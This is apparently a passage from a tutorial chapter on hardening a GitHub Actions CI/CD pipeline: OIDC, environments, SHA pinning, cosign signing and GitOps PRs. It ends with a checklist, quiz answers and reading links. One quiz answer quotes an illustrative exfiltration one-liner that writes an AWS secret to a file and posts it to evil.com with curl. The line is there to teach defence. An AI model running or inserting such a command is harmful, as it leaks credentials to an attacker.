      - uses: docker/build-push-action@10e90e3645eae34f1e60eeb005ba3a3d33f178e8 # v6.19.2
      - run: cosign sign --yes --recursive <IMAGE>@<DIGEST>   # keyless, 15.03
  update-gitops-pr:                        # stage 5: PR to the GitOps repo, not kubectl apply
    needs: build-sign-push
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    environment: bookstore-publish         # holds the GitOps token
    permissions: { contents: read }
    steps:
      - uses: peter-evans/create-pull-request@22a9089034f40e5a961c8808d113e2c98fb63676 # v7.0.11
        with: { token: '${{ secrets.GITOPS_PR_TOKEN }}' }   # PAT or App token, not GITHUB_TOKEN
```

Checklist:

- [ ] Five-job DAG: lint-test → integration-test → scan →
      build-sign-push → update-gitops-pr; fail-fast at each gate
- [ ] **OIDC** for ECR push (no static AWS keys in repo secrets);
      `id-token: write` on the build job only
- [ ] The `bookstore-publish` environment on the secret-needing jobs: a
      required reviewer, deployments from `main` only, and the secrets inside
      it (the `if:` stays as a convenience)
- [ ] No `pull_request_target` triggers anywhere; `contents: read` at
      workflow level, and each job's extra scope in its own `permissions:`
- [ ] Every third-party action pinned to a commit SHA, with the release
      in a comment; Trivy and cosign pinned by version
- [ ] Multi-arch buildx (amd64 + arm64) so Part 14 ch.09 Graviton
      migration is a config bump, not a code change
- [ ] cosign keyless sign with `--recursive`, and cosign attest a CycloneDX
      SBOM bound to the **digest** (not a tag), plus SLSA provenance from
      `actions/attest-build-provenance`; per-leg digest artifact for the fan-in
      into the GitOps PR job
- [ ] GitOps PR opened with a PAT or App token scoped to the GitOps repo;
      branch protection there: dev auto-merges; staging and prod need review
- [ ] Coverage gates calibrated to risk (read-only services: none;
      write-path: 70%; money: 80%)
- [ ] Third-party service images pinned by digest; CODEOWNERS on
      `.github/workflows/`

## Test your understanding

> Try each before opening the answer drawer. The act of trying is the
> exercise; the answer is the check.

1. **What is the "CI ate my repo" footgun, and what are the three structural
   defences the chapter's workflows use against it?**
    <details><summary>Show answer</summary>

    An untrusted PR (from a fork or external contributor) runs a workflow that
    has access to secrets: a single `echo $AWS_SECRET > /tmp/x; curl evil.com
    -d @/tmp/x` step exfiltrates everything the workflow can see. Three
    defences: (1) the `bookstore-publish` environment on the privileged jobs
    (sign, push, GitOps PR), with a reviewer and main-only deployments, so their
    secrets are not released to other branches (the `if:` is only a
    convenience); fork PRs run lint/test/scan only; (2) workflow-level `permissions:` minimal
    (`id-token: write` only when needed, default `contents: read`); (3)
    **don't** use `pull_request_target` against fork code unless the workflow
    is hardened. That trigger runs in the base repo's context with secrets,
    which is the exact attack surface. The combination of these three is what
    makes the workflow safe to expose to public-fork PRs.

    </details>

2. **Why does the chapter argue coverage gates should be *asymmetric* across
   services rather than one cluster-wide threshold?**
    <details><summary>Show answer</summary>

    Risk is asymmetric. payments-worker handles money: a bug is unrecoverable,
    so 80% coverage on every PR including informational ones is right. orders
    writes data: 70% on `main` only is right; PRs are advisory. catalog is
    read-only: no coverage gate, just the race detector. Cargo-culting one
    threshold (say "80% across the board") trains developers to ignore it: the
    catalog team adds noise tests to hit the number, the payments team feels
    the bar is too low, nobody trusts the metric. The chapter's discipline:
    coverage gates encode a real product decision, calibrated per-service.

    </details>

3. **Why does the GitOps job use a PAT or App token instead of the default
   `GITHUB_TOKEN`, and what would you see if `GITHUB_TOKEN` opened the PR?**
    <details><summary>Show answer</summary>

    Events triggered by `GITHUB_TOKEN` do not start new workflow runs, so a PR
    it opens gets no `pull_request` checks, and the required checks never run.
    The GitOps repo's branch protection then waits on checks that never arrive.
    [07.03](../07-delivery/03-cicd-pipeline.md) runs this and shows the empty
    check list. A PAT or App token scoped to `contents: write` and
    `pull-requests: write` on the GitOps repo starts the checks, and it keeps
    any compromise inside that one repo.

    </details>

4. **Hands-on extension: open a fork PR against the bookstore-platform CI
   workflow. What runs, what doesn't, and what does the run log show?**
    <details><summary>What you should see</summary>

    The lint, test, integration-test, and scan jobs run. They don't need
    secrets, they need only the public source code. The build-sign-push and
    update-gitops-pr jobs **skip** because of the `if: github.event_name ==
    'push' && github.ref == 'refs/heads/main'` guard; the run log shows them
    with a "skipped" status and a condition that didn't match. Critically, ECR
    push permissions and the GitOps repo PAT are never used in the fork's run
    because the jobs that would use them never executed. This is the chapter's
    structural defence in action. Fork contributors can pass tests and submit
    PRs without holding any credential the workflow has.

    </details>

5. **A job checks out, sets up Go and runs three test commands. A second job
   deploys with a secret on its own runner. Which tool fits each, and why?**
    <details><summary>Show answer</summary>

    The test steps are shared steps inside one job, so a composite action
    fits: the caller runs it as one step. The deploy needs a secret and a
    different runner. A composite action cannot read secrets and has no jobs,
    so a reusable workflow fits: it has jobs and can take secrets. The
    Bookstore already has one, `bookstore-pipeline.yml`.

    </details>

6. **What does `tag_matches` refuse, and why must the tag be annotated?**
    <details><summary>Show answer</summary>

    It refuses a tag that is not an annotated tag object, a tag whose message
    has no `image:` lines, and a tag whose `image:` lines differ from the pins
    at the tagged commit. Lab step 7 refused `v0.2.1`, whose digest is all
    zeros. The annotation is what carries the digests, and
    `%(contents)` reads the tag message. A lightweight tag points straight at
    a commit and has no message of its own, so the function checks the object
    type first.

    </details>

## Further reading

- **Rosso et al., _Production Kubernetes_, ch.11: Building Platform
  Services** (CI/CD as the delivery interface of an internal developer
  platform; the framing this chapter operationalises in GitHub Actions).
- **Humble & Farley, _Continuous Delivery_, ch.5–6** (the deployment-
  pipeline-as-code discipline this chapter implements; the gate-DAG
  here is a 2026 specialisation of Humble & Farley's 2010 architecture).
- **GitHub Actions docs: Security hardening for GitHub Actions**:
  <https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions>
  (the authoritative reference for `pull_request_target`, OIDC, and
  fork-PR isolation).
- Official / project docs: GitHub Actions:
  <https://docs.github.com/en/actions>; AWS OIDC for GitHub Actions:
  <https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_providers_create_oidc.html>;
  cosign keyless: <https://docs.sigstore.dev/cosign/openid_connect/>;
  Trivy: <https://aquasecurity.github.io/trivy/>; syft:
  <https://github.com/anchore/syft>.
- **GitHub Actions docs, for the extension sections:** [metadata syntax, for
  composite
  actions](https://docs.github.com/en/actions/reference/workflows-and-actions/metadata-syntax);
  [reusable workflows and composite actions
  compared](https://docs.github.com/en/actions/concepts/workflows-and-actions/reusable-workflows);
  [find and customize
  actions](https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/find-and-customize-actions);
  [control workflow
  concurrency](https://docs.github.com/en/actions/how-tos/write-workflows/choose-when-workflows-run/control-workflow-concurrency);
  [enable debug
  logging](https://docs.github.com/en/actions/how-tos/monitor-workflows/enable-debug-logging);
  [re-run workflows and
  jobs](https://docs.github.com/en/actions/how-tos/manage-workflow-runs/re-run-workflows-and-jobs).
- **act:** [not supported](https://nektosact.com/not_supported.html) and
  [runners](https://nektosact.com/usage/runners.html).
- **Versions and notes:** [Conventional Commits
  1.0.0](https://www.conventionalcommits.org/en/v1.0.0/) and [SemVer
  2.0.0](https://semver.org/); git-cliff
  [examples](https://git-cliff.org/docs/usage/examples/) and [bump
  version](https://git-cliff.org/docs/usage/bump-version); the
  [release-please CLI](https://github.com/googleapis/release-please/blob/main/docs/cli.md);
  [`gh release create`](https://cli.github.com/manual/gh_release_create) and
  [immutable
  releases](https://docs.github.com/en/code-security/concepts/supply-chain-security/immutable-releases).
